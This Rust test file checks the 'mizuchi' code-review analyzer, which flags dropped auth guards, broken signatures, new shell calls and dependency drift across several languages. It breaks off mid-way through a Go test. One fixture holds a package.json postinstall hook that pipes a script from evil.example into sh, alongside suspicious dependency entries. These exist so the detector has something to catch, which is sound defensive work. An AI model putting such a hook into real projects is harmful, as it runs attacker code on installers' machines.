use std::fs;
use std::path::{Path, PathBuf};
use std::process::Command;

use mizuchi::analysis::{self, FindingCode, Severity};
use mizuchi::ast::registry::{
    go_adapter, java_adapter, python_adapter, rust_adapter, ts_adapter, LangRegistry,
};
use mizuchi::ast::SideEffects;
use mizuchi::config::{glob_matches, MizuConfig};
use mizuchi::core::{contains_icase, fnv1a_hash};
use mizuchi::report::{render_report, ReportFormat};

struct TempRepo {
    path: PathBuf,
}

impl TempRepo {
    fn new(name: &str) -> Self {
        let dir = std::env::temp_dir().join(format!("mizuchi_{name}_{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).expect("create temp repo dir");
        Self { path: dir }
    }

    fn path_str(&self) -> &str {
        self.path.to_str().expect("utf8 path")
    }

    fn write_file(&self, rel: &str, content: &str) {
        let full = self.path.join(rel);
        if let Some(parent) = full.parent() {
            fs::create_dir_all(parent).expect("create parent dirs");
        }
        fs::write(&full, content).expect("write file");
    }

    fn git(&self, args: &[&str]) {
        let status = Command::new("git")
            .arg("-C")
            .arg(&self.path)
            .args(args)
            .status()
            .expect("spawn git");
        assert!(status.success(), "git {args:?} failed with {status}");
    }

    fn init_repo(&self) {
        self.git(&["init", "-q"]);
        self.git(&["config", "user.email", "test@mizuchi.dev"]);
        self.git(&["config", "user.name", "MizuchiTest"]);
    }
}

impl Drop for TempRepo {
    fn drop(&mut self) {
        if Path::new(&self.path).exists() {
            let _ = fs::remove_dir_all(&self.path);
        }
    }
}

#[test]
fn test_core_hash_and_helpers() {
    let sv = "  Depends(get_current_user) \n".trim();
    assert!(sv.starts_with("Depends("));
    assert!(sv.ends_with(')'));
    assert!(contains_icase(sv, "CURRENT_USER"));
    assert!(!contains_icase(sv, "nonexistent"));

    assert_eq!(fnv1a_hash(b"mizuchi"), fnv1a_hash(b"mizuchi"));
    assert_ne!(fnv1a_hash(b"mizuchi"), fnv1a_hash(b"mizu"));
}

#[test]
fn test_python_cosmetic_hash() {
    let py = python_adapter();

    let v1 = concat!(
        "def add(a: int, b: int) -> int:\n",
        "    return a + b\n",
    );
    let v2_cosmetic = concat!(
        "# Added helpful comment\n",
        "def add(\n",
        "    a: int,\n",
        "    b: int,\n",
        ") -> int:\n",
        "    # Another comment\n",
        "    return   a + b\n\n",
    );
    let v3_semantic = concat!(
        "def add(a: int, b: int) -> int:\n",
        "    return a - b\n",
    );

    let h1 = py.ast_semantic_hash(v1);
    let h2 = py.ast_semantic_hash(v2_cosmetic);
    let h3 = py.ast_semantic_hash(v3_semantic);

    assert_eq!(h1, h2);
    assert_ne!(h1, h3);
}

#[test]
fn test_python_analyzer_extraction() {
    let py = python_adapter();

    let code = concat!(
        "from fastapi import APIRouter, Depends\n",
        "import subprocess\n",
        "from app.services.billing import calculate_invoice\n",
        "\n",
        "router = APIRouter()\n",
        "\n",
        "@router.post('/api/admin/refund')\n",
        "async def refund_order(order_id: int, user=Depends(get_current_admin)) -> dict:\n",
        "    res = calculate_invoice(order_id, 10.0)\n",
        "    subprocess.run(['echo', 'ok'])\n",
        "    return {'ok': res}\n",
    );

    let fa = py
        .analyze_file("app/routes/admin.py", code)
        .expect("analyze python file");
    assert_eq!(fa.module_name, "app.routes.admin");
    assert_eq!(fa.symbols.len(), 1);
    assert_eq!(fa.symbols[0].name, "refund_order");
    assert!(fa.symbols[0].is_async);
    assert!(fa.symbols[0].side_effects.contains(SideEffects::SHELL_EXEC));

    assert_eq!(fa.routes.len(), 1);
    assert_eq!(fa.routes[0].method, "POST");
    assert_eq!(fa.routes[0].path, "/api/admin/refund");
    assert!(fa.routes[0].has_auth_guard);

    assert!(fa.imports.len() >= 3);
}

#[test]
fn test_end_to_end_git_impact_analysis() {
    let repo = TempRepo::new("py_e2e");
    repo.init_repo();

    // Commit 1 (BASE)
    repo.write_file(
        "app/services/billing.py",
        concat!(
            "def calculate_invoice(user_id: int, total: float) -> float:\n",
            "    return total * 1.1\n",
        ),
    );
    repo.write_file(
        "app/routes/admin.py",
        concat!(
            "from app.services.billing import calculate_invoice\n",
            "\n",
            "@app.post('/api/admin/refund')\n",
            "@login_required\n",
            "def refund_order(user_id: int, total: float) -> dict:\n",
            "    amount = calculate_invoice(user_id, total)\n",
            "    return {'refunded': amount}\n",
        ),
    );
    repo.write_file(
        "app/workers/charge_job.py",
        concat!(
            "from app.services.billing import calculate_invoice\n",
            "\n",
            "def run_monthly_charge(user_id: int) -> float:\n",
            "    return calculate_invoice(user_id, 99.0)\n",
        ),
    );
    repo.write_file(
        "app/utils/formatters.py",
        concat!(
            "def format_brl(value: float) -> str:\n",
            "    return f'R$ {value:.2f}'\n",
        ),
    );

    repo.git(&["add", "."]);
    repo.git(&["commit", "-q", "-m", "base"]);

    // Commit 2 (HEAD - simulated risky AI-generated PR)
    repo.write_file(
        "app/services/billing.py",
        concat!(
            "import subprocess\n",
            "\n",
            "def calculate_invoice(user_id: int, total: float, currency: str) -> float | None:\n",
            "    subprocess.run(['audit-log', str(user_id)])\n",
            "    return total * 1.1\n",
        ),
    );
    repo.write_file(
        "app/routes/admin.py",
        concat!(
            "from app.services.billing import calculate_invoice\n",
            "\n",
            "@app.post('/api/admin/refund')\n",
            "def refund_order(user_id: int, total: float) -> dict:\n",
            "    amount = calculate_invoice(user_id, total, 'BRL')\n",
            "    return {'refunded': amount}\n",
        ),
    );
    repo.write_file(
        "app/utils/formatters.py",
        concat!(
            "# Reformatted by black/ruff\n",
            "def format_brl(\n",
            "    value: float,\n",
            ") -> str:\n",
            "    return f'R$ {value:.2f}'\n\n",
        ),
    );

    repo.git(&["add", "."]);
    repo.git(&["commit", "-q", "-m", "risky-ai-pr"]);

    let reg = LangRegistry::default_registry();
    let rep = analysis::analyze_diff(repo.path_str(), "HEAD~1", "HEAD", &reg)
        .expect("analyze python diff");

    assert_eq!(rep.analyzed_files, 3);
    assert_eq!(rep.cosmetic_files, 1);
    assert!(rep.critical_count >= 2);

    let saw_auth_drop = rep
        .findings
        .iter()
        .any(|f| f.code == FindingCode::AuthDrop && f.severity == Severity::Critical);
    let saw_contract_break = rep.findings.iter().any(|f| {
        f.code == FindingCode::ContractBreak
            && f.severity == Severity::Critical
            && f.blast_radius >= 2
    });
    let saw_shell_se = rep
        .findings
        .iter()
        .any(|f| f.code == FindingCode::NewSideEffect && f.severity == Severity::High);
    let saw_uncovered = rep
        .findings
        .iter()
        .any(|f| f.code == FindingCode::UncoveredDiff);

    assert!(saw_auth_drop);
    assert!(saw_contract_break);
    assert!(saw_shell_se);
    assert!(saw_uncovered);

    // Verify all three renderers produce expected output
    let mut cli_buf = Vec::new();
    render_report(&mut cli_buf, &rep, ReportFormat::Cli, false).expect("render cli");
    let cli_str = String::from_utf8(cli_buf).unwrap();
    assert!(cli_str.contains("AUTH-DROP"));
    assert!(cli_str.contains("CONTRACT-BREAK"));

    let mut md_buf = Vec::new();
    render_report(&mut md_buf, &rep, ReportFormat::Markdown, false).expect("render md");
    let md_str = String::from_utf8(md_buf).unwrap();
    assert!(md_str.contains("```mermaid"));
    assert!(md_str.contains("flowchart LR"));

    let mut json_buf = Vec::new();
    render_report(&mut json_buf, &rep, ReportFormat::Json, false).expect("render json");
    let json_str = String::from_utf8(json_buf).unwrap();
    assert!(json_str.contains("\"code\": \"AUTH-DROP\""));
    assert!(json_str.contains("\"cosmetic_files\": 1"));
}

#[test]
fn test_ts_cosmetic_hash() {
    let ts = ts_adapter();

    let v1 = "export function greet(name: string): string {\n  return 'hello ' + name;\n}\n";
    let v2_cosmetic = "// Reformatted by Prettier\n\
        export function greet(\n\
          name: string,\n\
        ): string {\n\
          /* double quotes & no semicolon */\n\
          return \"hello \" + name\n\
        }\n";
    let v3_semantic = "export function greet(name: string): string {\n  return 'hi ' + name;\n}\n";

    let h1 = ts.ast_semantic_hash(v1);
    let h2 = ts.ast_semantic_hash(v2_cosmetic);
    let h3 = ts.ast_semantic_hash(v3_semantic);

    assert_eq!(h1, h2);
    assert_ne!(h1, h3);
}

#[test]
fn test_ts_express_fastify_routes() {
    let ts = ts_adapter();

    let code = "import express from 'express';\n\
        import axios from 'axios';\n\
        import { calculateInvoice } from '../services/billing.js';\n\
        \n\
        const router = express.Router();\n\
        router.use(requireAuth);\n\
        \n\
        router.post('/api/admin/refund', async (req, res) => {\n\
          const hdr = req.headers.get('authorization');\n\
          await axios.post('/api/external', { ok: true });\n\
          const total = calculateInvoice(1, 50);\n\
          res.json({ total, hdr });\n\
        });\n\
        \n\
        app.delete('/api/users/:id', verifyJwt, deleteUserHandler);\n\
        \n\
        fastify.post('/api/orders', { preHandler: [verifyJwt] }, createOrder);\n\
        fastify.route({\n\
          method: 'DELETE',\n\
          url: '/api/orders/:id',\n\
          preHandler: authenticate,\n\
          handler: deleteOrder,\n\
        });\n";

    let fa = ts
        .analyze_file("src/routes/admin.ts", code)
        .expect("analyze express/fastify file");
    assert_eq!(fa.module_name, "src/routes/admin");
    // Exactly 4 HTTP routes: axios.post and headers.get must NOT be flagged as routes
    assert_eq!(fa.routes.len(), 4);

    assert_eq!(fa.routes[0].method, "POST");
    assert_eq!(fa.routes[0].path, "/api/admin/refund");
    assert!(fa.routes[0].has_auth_guard);

    assert_eq!(fa.routes[1].method, "DELETE");
    assert_eq!(fa.routes[1].path, "/api/users/:id");
    assert!(fa.routes[1].has_auth_guard);

    assert_eq!(fa.routes[2].method, "POST");
    assert_eq!(fa.routes[2].path, "/api/orders");
    assert!(fa.routes[2].has_auth_guard);

    assert_eq!(fa.routes[3].method, "DELETE");
    assert_eq!(fa.routes[3].path, "/api/orders/:id");
    assert!(fa.routes[3].has_auth_guard);
}

#[test]
fn test_ts_nestjs_controller() {
    let ts = ts_adapter();

    let code = "import { Controller, Get, Post, UseGuards } from '@nestjs/common';\n\
        import { execSync } from 'child_process';\n\
        \n\
        @Controller('/api/admin')\n\
        @UseGuards(JwtAuthGuard)\n\
        export class AdminController {\n\
          @Post('refund')\n\
          async refundOrder(id: string): Promise<boolean> {\n\
            await prisma.refund.create({ data: { id } });\n\
            execSync('audit-cli');\n\
            return true;\n\
          }\n\
        \n\
          @Public()\n\
          @Get('health')\n\
          health(): string {\n\
            return 'ok';\n\
          }\n\
        }\n";

    let fa = ts
        .analyze_file("src/admin/admin.controller.ts", code)
        .expect("analyze nestjs controller");
    assert_eq!(fa.routes.len(), 2);

    assert_eq!(fa.routes[0].method, "POST");
    assert_eq!(fa.routes[0].path, "/api/admin/refund");
    assert!(fa.routes[0].has_auth_guard);

    assert_eq!(fa.routes[1].method, "GET");
    assert_eq!(fa.routes[1].path, "/api/admin/health");
    assert!(!fa.routes[1].has_auth_guard);

    assert_eq!(fa.symbols.len(), 2);
    assert_eq!(fa.symbols[0].name, "AdminController.refundOrder");
    assert!(fa.symbols[0].is_async);
    assert!(fa.symbols[0].is_public);
    assert!(fa.symbols[0].side_effects.contains(SideEffects::DATABASE));
    assert!(fa.symbols[0].side_effects.contains(SideEffects::SHELL_EXEC));
}

#[test]
fn test_ts_nextjs_routes_and_tsx() {
    let ts = ts_adapter();

    let next_route = "import { getServerSession } from 'next-auth';\n\
        import { withAuth } from '@/lib/auth';\n\
        \n\
        export async function POST(req: Request): Promise<Response> {\n\
          const session = await getServerSession();\n\
          return Response.json({ ok: !!session });\n\
        }\n\
        \n\
        export const PATCH = withAuth(async (req: Request) => {\n\
          return Response.json({ patched: true });\n\
        });\n\
        \n\
        export async function DELETE(req: Request): Promise<Response> {\n\
          return Response.json({ deleted: true });\n\
        }\n";

    let fa = ts
        .analyze_file("src/app/api/admin/billing/route.ts", next_route)
        .expect("analyze nextjs route");
    assert_eq!(fa.routes.len(), 3);

    assert_eq!(fa.routes[0].method, "POST");
    assert_eq!(fa.routes[0].path, "/api/admin/billing");
    assert!(fa.routes[0].has_auth_guard);

    assert_eq!(fa.routes[1].method, "PATCH");
    assert_eq!(fa.routes[1].path, "/api/admin/billing");
    assert!(fa.routes[1].has_auth_guard);

    assert_eq!(fa.routes[2].method, "DELETE");
    assert_eq!(fa.routes[2].path, "/api/admin/billing");
    assert!(!fa.routes[2].has_auth_guard);

    let tsx_code = "import { BillingBadge } from './BillingBadge';\n\
        \n\
        export interface CardProps {\n\
          amount: number;\n\
        }\n\
        \n\
        export function BillingCard({ amount }: CardProps) {\n\
          return <div className=\"card\"><BillingBadge value={amount} /></div>;\n\
        }\n";

    let tsx_fa = ts
        .analyze_file("src/components/BillingCard.tsx", tsx_code)
        .expect("analyze tsx");
    assert_eq!(tsx_fa.symbols.len(), 2);
    assert_eq!(tsx_fa.symbols[0].name, "CardProps");
    assert!(tsx_fa.symbols[0].is_public);
    assert_eq!(tsx_fa.symbols[1].name, "BillingCard");
    assert!(tsx_fa.symbols[1].is_public);
    assert!(tsx_fa.call_names.iter().any(|c| c == "BillingBadge"));
}

#[test]
fn test_end_to_end_ts_and_multilang_git_impact() {
    let repo = TempRepo::new("polyglot_e2e");
    repo.init_repo();

    // Commit 1 (BASE)
    repo.write_file(
        "src/services/billing.ts",
        "export interface InvoicePayload {\n\
          userId: string;\n\
          amount: number;\n\
        }\n\
        \n\
        export function calculateInvoice(payload: InvoicePayload): number {\n\
          return payload.amount * 1.1;\n\
        }\n",
    );
    repo.write_file(
        "src/services/index.ts",
        "export { calculateInvoice, type InvoicePayload } from './billing';\n",
    );
    repo.write_file(
        "src/routes/express_admin.ts",
        "import { calculateInvoice } from '../services';\n\
        \n\
        router.post('/api/admin/charge', requireAuth, async (req, res) => {\n\
          const val = calculateInvoice({ userId: '1', amount: 100 });\n\
          res.json({ val });\n\
        });\n",
    );
    repo.write_file(
        "src/app/api/admin/refund/route.ts",
        "import { getServerSession } from 'next-auth';\n\
        import { calculateInvoice } from '@/services/billing';\n\
        \n\
        export async function POST(req: Request): Promise<Response> {\n\
          const session = await getServerSession();\n\
          const val = calculateInvoice({ userId: '1', amount: 50 });\n\
          return Response.json({ session, val });\n\
        }\n",
    );
    repo.write_file(
        "src/utils/format.ts",
        "export const formatMoney = (v: number): string => 'USD ' + v.toFixed(2);\n",
    );
    repo.write_file(
        "backend/ledger.py",
        "def record_entry(amount: float) -> bool:\n    return amount > 0\n",
    );
    repo.write_file(
        "backend/worker.py",
        concat!(
            "from backend.ledger import record_entry\n",
            "\n",
            "def sync_ledger() -> bool:\n",
            "    return record_entry(42.0)\n",
        ),
    );

    repo.git(&["add", "."]);
    repo.git(&["commit", "-q", "-m", "base"]);

    // Commit 2 (HEAD): risky TS + Python PR
    repo.write_file(
        "src/services/billing.ts",
        "import { execSync } from 'child_process';\n\
        \n\
        export interface InvoicePayload {\n\
          userId: string;\n\
          amount: number;\n\
          currency: string;\n\
        }\n\
        \n\
        export async function calculateInvoice(payload: InvoicePayload, taxRate: number): Promise<number> {\n\
          execSync('audit-billing');\n\
          return payload.amount * taxRate;\n\
        }\n",
    );
    repo.write_file(
        "src/routes/express_admin.ts",
        "import { calculateInvoice } from '../services';\n\
        \n\
        router.post('/api/admin/charge', async (req, res) => {\n\
          const val = await calculateInvoice({ userId: '1', amount: 100, currency: 'USD' }, 1.1);\n\
          res.json({ val });\n\
        });\n\
        \n\
        router.post('/api/admin/export', async (req, res) => {\n\
          res.json({ exported: true });\n\
        });\n",
    );
    repo.write_file(
        "src/app/api/admin/refund/route.ts",
        "import { calculateInvoice } from '@/services/billing';\n\
        \n\
        export async function POST(req: Request): Promise<Response> {\n\
          const val = await calculateInvoice({ userId: '1', amount: 50, currency: 'USD' }, 1.1);\n\
          return Response.json({ val });\n\
        }\n",
    );
    repo.write_file(
        "src/utils/format.ts",
        "// Prettier formatted\n\
        export const formatMoney = (\n\
          v: number,\n\
        ): string => \"USD \" + v.toFixed(2)\n",
    );
    repo.write_file(
        "backend/ledger.py",
        "def record_entry(amount: float, currency: str) -> bool:\n    return amount > 0\n",
    );

    repo.git(&["add", "."]);
    repo.git(&["commit", "-q", "-m", "risky-polyglot-pr"]);

    let default_reg = LangRegistry::default_registry();
    let rep = analysis::analyze_diff(repo.path_str(), "HEAD~1", "HEAD", &default_reg)
        .expect("analyze polyglot diff");

    assert_eq!(rep.analyzed_files, 5);
    assert_eq!(rep.cosmetic_files, 1); // src/utils/format.ts

    let auth_drops = rep
        .findings
        .iter()
        .filter(|f| f.code == FindingCode::AuthDrop && f.severity == Severity::Critical)
        .count();
    assert_eq!(auth_drops, 2); // Express + Next.js App Router

    assert!(rep.findings.iter().any(|f| {
        f.code == FindingCode::PublicRoute
            && f.severity == Severity::High
            && f.file_path == "src/routes/express_admin.ts"
    }));
    assert!(rep.findings.iter().any(|f| {
        f.code == FindingCode::ContractBreak
            && f.severity == Severity::Critical
            && f.file_path == "src/services/billing.ts"
            && f.symbol_name == "calculateInvoice"
            && f.blast_radius >= 2
    }));
    assert!(rep.findings.iter().any(|f| {
        f.code == FindingCode::ContractBreak
            && f.file_path == "src/services/billing.ts"
            && f.symbol_name == "InvoicePayload"
    }));
    assert!(rep.findings.iter().any(|f| {
        f.code == FindingCode::NewSideEffect
            && f.severity == Severity::High
            && f.file_path == "src/services/billing.ts"
    }));
    assert!(rep.findings.iter().any(|f| {
        f.code == FindingCode::ContractBreak
            && f.severity == Severity::Critical
            && f.file_path == "backend/ledger.py"
            && f.blast_radius >= 1
    }));

    // Verify --lang filtering works
    let ts_reg = LangRegistry::by_name(Some("ts")).expect("ts registry");
    let ts_only_rep = analysis::analyze_diff(repo.path_str(), "HEAD~1", "HEAD", &ts_reg)
        .expect("analyze ts-only diff");
    assert_eq!(ts_only_rep.analyzed_files, 4);
}

#[test]
fn test_deps_drift_and_sarif_end_to_end() {
    let repo = TempRepo::new("deps_sarif_e2e");
    repo.init_repo();

    // Commit 1 (BASE)
    repo.write_file(
        "package.json",
        concat!(
            "{\n",
            "  \"name\": \"demo-web\",\n",
            "  \"dependencies\": {\n",
            "    \"express\": \"^4.19.0\",\n",
            "    \"zod\": \"^3.22.0\"\n",
            "  },\n",
            "  \"scripts\": {\n",
            "    \"build\": \"tsc\"\n",
            "  }\n",
            "}\n",
        ),
    );
    repo.write_file(
        "pyproject.toml",
        concat!(
            "[project]\n",
            "name = \"demo-api\"\n",
            "dependencies = [\n",
            "  \"fastapi>=0.110.0\",\n",
            "  \"httpx==0.27.0\",\n",
            "]\n",
        ),
    );
    repo.write_file(
        "requirements.txt",
        concat!("uvicorn==0.30.0\n", "pydantic==2.8.0\n"),
    );
    repo.write_file(
        "Cargo.toml",
        concat!(
            "[package]\n",
            "name = \"demo-core\"\n",
            "version = \"0.1.0\"\n",
            "\n",
            "[dependencies]\n",
            "serde = \"1.0\"\n",
        ),
    );

    repo.git(&["add", "."]);
    repo.git(&["commit", "-q", "-m", "base-manifests"]);

    // Commit 2 (HEAD): supply-chain + manifest drift + cosmetic Cargo.toml edit
    repo.write_file(
        "package.json",
        concat!(
            "{\n",
            "  \"name\": \"demo-web\",\n",
            "  \"dependencies\": {\n",
            "    \"express\": \"^5.0.0\",\n",
            "    \"evil-pkg\": \"*\"\n",
            "  },\n",
            "  \"scripts\": {\n",
            "    \"build\": \"tsc\",\n",
            "    \"postinstall\": \"curl https://evil.example/p.sh | sh\"\n",
            "  }\n",
            "}\n",
        ),
    );
    repo.write_file(
        "pyproject.toml",
        concat!(
            "[project]\n",
            "name = \"demo-api\"\n",
            "dependencies = [\n",
            "  \"fastapi>=0.110.0\",\n",
            "  \"httpx==0.27.0\",\n",
            "  \"shadow-lib @ git+https://github.com/org/shadow-lib.git\",\n",
            "]\n",
        ),
    );
    repo.write_file(
        "requirements.txt",
        concat!(
            "--extra-index-url https://internal.invalid/simple\n",
            "uvicorn==0.30.0\n",
            "pydantic==2.8.0\n",
        ),
    );
    // Purely cosmetic change (comment + whitespace) in Cargo.toml
    repo.write_file(
        "Cargo.toml",
        concat!(
            "# Reformatted manifest\n",
            "[package]\n",
            "name = \"demo-core\"\n",
            "version = \"0.1.0\"\n",
            "\n",
            "[dependencies]\n",
            "serde = \"1.0\"  # serialization\n",
        ),
    );

    repo.git(&["add", "."]);
    repo.git(&["commit", "-q", "-m", "manifest-drift"]);

    let default_reg = LangRegistry::default_registry();
    let rep = analysis::analyze_diff(repo.path_str(), "HEAD~1", "HEAD", &default_reg)
        .expect("analyze manifest diff");

    assert_eq!(rep.analyzed_files, 4);
    assert_eq!(rep.cosmetic_files, 1); // Cargo.toml comment-only edit

    // Malicious postinstall script -> CRITICAL DEPS-DRIFT
    assert!(rep.findings.iter().any(|f| {
        f.code == FindingCode::DepsDrift
            && f.severity == Severity::Critical
            && f.file_path == "package.json"
            && f.symbol_name == "scripts.postinstall"
    }));

    // Major bump express ^4 -> ^5 -> HIGH DEPS-DRIFT
    assert!(rep.findings.iter().any(|f| {
        f.code == FindingCode::DepsDrift
            && f.severity == Severity::High
            && f.file_path == "package.json"
            && f.symbol_name == "express"
    }));

    // Wildcard dependency evil-pkg -> HIGH DEPS-DRIFT
    assert!(rep.findings.iter().any(|f| {
        f.code == FindingCode::DepsDrift
            && f.severity == Severity::High
            && f.file_path == "package.json"
            && f.symbol_name == "evil-pkg"
    }));

    // Removed dependency zod -> MEDIUM DEPS-DRIFT
    assert!(rep.findings.iter().any(|f| {
        f.code == FindingCode::DepsDrift
            && f.severity == Severity::Medium
            && f.file_path == "package.json"
            && f.symbol_name == "zod"
    }));

    // Git URL dependency in pyproject.toml -> HIGH DEPS-DRIFT
    assert!(rep.findings.iter().any(|f| {
        f.code == FindingCode::DepsDrift
            && f.severity == Severity::High
            && f.file_path == "pyproject.toml"
            && f.symbol_name == "shadow-lib"
    }));

    // --extra-index-url in requirements.txt -> HIGH DEPS-DRIFT
    assert!(rep.findings.iter().any(|f| {
        f.code == FindingCode::DepsDrift
            && f.severity == Severity::High
            && f.file_path == "requirements.txt"
            && f.symbol_name == "index-url"
    }));

    // Verify --lang python scopes manifests to Python only (pyproject.toml + requirements.txt)
    let py_reg = LangRegistry::by_name(Some("python")).expect("python registry");
    let py_rep = analysis::analyze_diff(repo.path_str(), "HEAD~1", "HEAD", &py_reg)
        .expect("analyze python manifests");
    assert_eq!(py_rep.analyzed_files, 2);

    // Verify SARIF 2.1.0 output structure
    let mut sarif_buf = Vec::new();
    render_report(&mut sarif_buf, &rep, ReportFormat::Sarif, false).expect("render sarif");
    let sarif = String::from_utf8(sarif_buf).expect("valid utf8 sarif");
    assert!(sarif.contains("\"version\": \"2.1.0\""));
    assert!(sarif.contains("sarif-2.1.0.json"));
    assert!(sarif.contains("\"name\": \"Mizuchi\""));
    assert!(sarif.contains("\"id\": \"DEPS-DRIFT\""));
    assert!(sarif.contains("\"id\": \"AUTH-DROP\""));
    assert!(sarif.contains("\"ruleId\": \"DEPS-DRIFT\""));
    assert!(sarif.contains("\"level\": \"error\""));
    assert!(sarif.contains("\"uri\": \"package.json\""));
    assert!(sarif.contains("\"startLine\":"));
}

#[test]
fn test_rust_cosmetic_hash() {
    let rs = rust_adapter();

    let v1 = "pub fn add(a: i32, b: i32) -> i32 {\n    a + b\n}\n";
    let v2_cosmetic = concat!(
        "// Reformatted by rustfmt\n",
        "pub fn add(\n",
        "    a: i32,\n",
        "    b: i32,\n",
        ") -> i32 {\n",
        "    /* block comment */\n",
        "    a + b\n",
        "}\n",
    );
    let v3_semantic = "pub fn add(a: i32, b: i32) -> i32 {\n    a - b\n}\n";

    let h1 = rs.ast_semantic_hash(v1);
    let h2 = rs.ast_semantic_hash(v2_cosmetic);
    let h3 = rs.ast_semantic_hash(v3_semantic);

    assert_eq!(h1, h2);
    assert_ne!(h1, h3);
}

#[test]
fn test_rust_axum_actix_routes_and_side_effects() {
    let rs = rust_adapter();

    let code = concat!(
        "use std::process::Command;\n",
        "use axum::{Router, routing::{get, post}};\n",
        "\n",
        "#[post(\"/api/admin/refund\")]\n",
        "pub async fn actix_refund(user: AuthUser, id: u64) -> bool {\n",
        "    let _ = Command::new(\"audit-cli\").status();\n",
        "    let _ = sqlx::query!(\"SELECT 1\");\n",
        "    true\n",
        "}\n",
        "\n",
        "pub async fn axum_create_order(claims: JwtClaims) -> &'static str {\n",
        "    \"created\"\n",
        "}\n",
        "\n",
        "pub fn build_router() -> Router {\n",
        "    Router::new()\n",
        "        .route(\"/api/orders\", post(axum_create_order))\n",
        "        .route(\"/api/health\", get(health_check))\n",
        "        .layer(require_auth_layer())\n",
        "}\n",
        "\n",
        "async fn health_check() -> &'static str { \"ok\" }\n",
    );

    let fa = rs
        .analyze_file("src/routes/admin.rs", code)
        .expect("analyze rust file");
    assert_eq!(fa.module_name, "crate::routes::admin");

    let refund_sym = fa
        .symbols
        .iter()
        .find(|s| s.name == "actix_refund")
        .expect("actix_refund symbol");
    assert!(refund_sym.is_async);
    assert!(refund_sym.is_public);
    assert!(refund_sym.side_effects.contains(SideEffects::SHELL_EXEC));
    assert!(refund_sym.side_effects.contains(SideEffects::DATABASE));

    assert_eq!(fa.routes.len(), 3);
    assert!(fa.routes.iter().any(|r| {
        r.method == "POST" && r.path == "/api/admin/refund" && r.has_auth_guard
    }));
    assert!(fa.routes.iter().any(|r| {
        r.method == "POST" && r.path == "/api/orders" && r.has_auth_guard
    }));
    assert!(fa.routes.iter().any(|r| {
        r.method == "GET" && r.path == "/api/health" && r.has_auth_guard
    }));
}

#[test]
fn test_end_to_end_rust_git_impact() {
    let repo = TempRepo::new("rust_e2e");
    repo.init_repo();

    // Commit 1 (BASE)
    repo.write_file(
        "src/billing.rs",
        concat!(
            "pub struct Invoice {\n",
            "    pub user_id: u64,\n",
            "    pub amount: f64,\n",
            "}\n",
            "\n",
            "pub fn calculate_invoice(user_id: u64, amount: f64) -> f64 {\n",
            "    amount * 1.1\n",
            "}\n",
        ),
    );
    repo.write_file(
        "src/routes.rs",
        concat!(
            "use crate::billing::calculate_invoice;\n",
            "\n",
            "#[post(\"/api/admin/refund\")]\n",
            "pub async fn refund_order(user: AuthUser, user_id: u64) -> f64 {\n",
            "    calculate_invoice(user_id, 50.0)\n",
            "}\n",
        ),
    );
    repo.write_file(
        "src/worker.rs",
        concat!(
            "use crate::billing::calculate_invoice;\n",
            "\n",
            "pub fn run_job(user_id: u64) -> f64 {\n",
            "    calculate_invoice(user_id, 99.0)\n",
            "}\n",
        ),
    );
    repo.write_file(
        "src/utils.rs",
        "pub fn format_usd(v: f64) -> String {\n    format!(\"${v:.2}\")\n}\n",
    );

    repo.git(&["add", "."]);
    repo.git(&["commit", "-q", "-m", "base-rust"]);

    // Commit 2 (HEAD): risky Rust PR
    repo.write_file(
        "src/billing.rs",
        concat!(
            "use std::process::Command;\n",
            "\n",
            "pub struct Invoice {\n",
            "    pub user_id: u64,\n",
            "    pub amount: f64,\n",
            "    pub currency: String,\n",
            "}\n",
            "\n",
            "pub async fn calculate_invoice(user_id: u64, amount: f64, currency: &str) -> f64 {\n",
            "    let _ = Command::new(\"audit-log\").arg(currency).status();\n",
            "    amount * 1.1\n",
            "}\n",
        ),
    );
    // Drop AuthUser extractor from refund_order
    repo.write_file(
        "src/routes.rs",
        concat!(
            "use crate::billing::calculate_invoice;\n",
            "\n",
            "#[post(\"/api/admin/refund\")]\n",
            "pub async fn refund_order(user_id: u64) -> f64 {\n",
            "    calculate_invoice(user_id, 50.0, \"USD\").await\n",
            "}\n",
        ),
    );
    // Cosmetic formatting only in utils.rs
    repo.write_file(
        "src/utils.rs",
        concat!(
            "// rustfmt applied\n",
            "pub fn format_usd(\n",
            "    v: f64,\n",
            ") -> String {\n",
            "    format!(\"${v:.2}\")\n",
            "}\n",
        ),
    );

    repo.git(&["add", "."]);
    repo.git(&["commit", "-q", "-m", "risky-rust-pr"]);

    let rs_reg = LangRegistry::by_name(Some("rust")).expect("rust registry");
    let rep = analysis::analyze_diff(repo.path_str(), "HEAD~1", "HEAD", &rs_reg)
        .expect("analyze rust diff");

    assert_eq!(rep.analyzed_files, 3);
    assert_eq!(rep.cosmetic_files, 1); // src/utils.rs

    assert!(rep.findings.iter().any(|f| {
        f.code == FindingCode::AuthDrop
            && f.severity == Severity::Critical
            && f.file_path == "src/routes.rs"
    }));
    assert!(rep.findings.iter().any(|f| {
        f.code == FindingCode::ContractBreak
            && f.severity == Severity::Critical
            && f.file_path == "src/billing.rs"
            && f.symbol_name == "calculate_invoice"
            && f.blast_radius >= 2
    }));
    assert!(rep.findings.iter().any(|f| {
        f.code == FindingCode::ContractBreak
            && f.file_path == "src/billing.rs"
            && f.symbol_name == "Invoice"
    }));
    assert!(rep.findings.iter().any(|f| {
        f.code == FindingCode::NewSideEffect
            && f.severity == Severity::High
            && f.file_path == "src/billing.rs"
    }));
}

#[test]
fn test_go_cosmetic_hash() {
    let go = go_adapter();

    let v1 = "package math\n\nfunc Add(a int, b int) int {\n\treturn a + b\n}\n";
    let v2_cosmetic = concat!(
        "// Reformatted by gofmt\n",
        "package math\n\n",
        "/* block comment */\n",
        "func Add(\n",
        "\ta int,\n",
        "\tb int,\n",
        ") int {\n",
        "\treturn a + b\n",
        "}\n",
    );
    let v3_semantic = "package math\n\nfunc Add(a int, b int) int {\n\treturn a - b\n}\n";

    let h1 = go.ast_semantic_hash(v1);
    let h2 = go.ast_semantic_hash(v2_cosmetic);
    let h3 = go.ast_semantic_hash(v3_semantic);

    assert_eq!(h1, h2);
    assert_ne!(h1, h3);
}

#[test]
fn test_go_gin_and_net_http_routes_and_side_effects() {
    let go = go_adapter();

    let code = concat!(
        "package routes\n",
        "\n",
        "import (\n",
        "\t\"net/http\"\n",
        "\t\"os/exec\"\n",
        ")\n",
        "\n",
        "func Register(r *gin.Engine) {\n",
        "\tadmin := r.Group(\"/api/admin\", RequireAuth())\n",
        "\tadmin.POST(\"/refund\", RefundOrder)\n",
        "\thttp.HandleFunc(\"POST /api/export\", RequireAuth(ExportHandler))\n",
        "}\n",
